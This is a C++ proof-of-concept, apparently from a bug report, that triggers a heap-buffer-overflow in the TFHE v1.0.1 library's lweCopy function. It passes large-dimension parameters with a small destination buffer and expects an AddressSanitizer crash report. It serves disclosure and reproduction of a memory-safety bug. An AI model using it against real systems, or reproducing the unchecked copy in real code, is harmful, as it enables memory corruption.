// PoC for BUG#20 (TFHE BUG#271-4, TFHE v1.0.1)
// Heap-buffer-overflow in lweCopy (src/libtfhe/lwe-functions.cpp).
//
// Trigger (Table 1 / BUG20 report): lweCopy copies params->n torus
// coefficients from the source sample into the destination without checking
// that the destination was allocated for the same dimension:
//     for (int i = 0; i < n; ++i) result->a[i] = sample->a[i];
// Passing a large-n params together with a small-n destination writes past
// the end of result->a (Eidolon: 345.12s to find, ASan heap-buffer-overflow).
//
// Expected (v1.0.1, -fsanitize=address):
//   AddressSanitizer: heap-buffer-overflow ... WRITE ... in lweCopy
//
// Build & run: ../build.sh (see bug_reports/tfhe/poc/build.sh)

#include <cstdio>
#include <tfhe/lwe-functions.h>
#include <tfhe/lweparams.h>
#include <tfhe/lwesamples.h>

int main() {
    const double alpha = 1e-6;

    LweParams* big_params = new_LweParams(630, alpha, alpha);   // params passed to lweCopy
    LweParams* small_params = new_LweParams(64, alpha, alpha);  // destination allocation

    LweSample* dst = new_LweSample(small_params);  // a[] has room for 64 coefficients
    LweSample* src = new_LweSample(big_params);    // a[] has 630 coefficients

    lweCopy(dst, src, big_params);  // BUG: writes 630 coefficients into dst->a[64]

    printf("BUG#20 PoC finished without sanitizer report (bug not triggered)\n");
    delete_LweSample(dst);
    delete_LweSample(src);
    delete_LweParams(big_params);
    delete_LweParams(small_params);
    return 0;
}
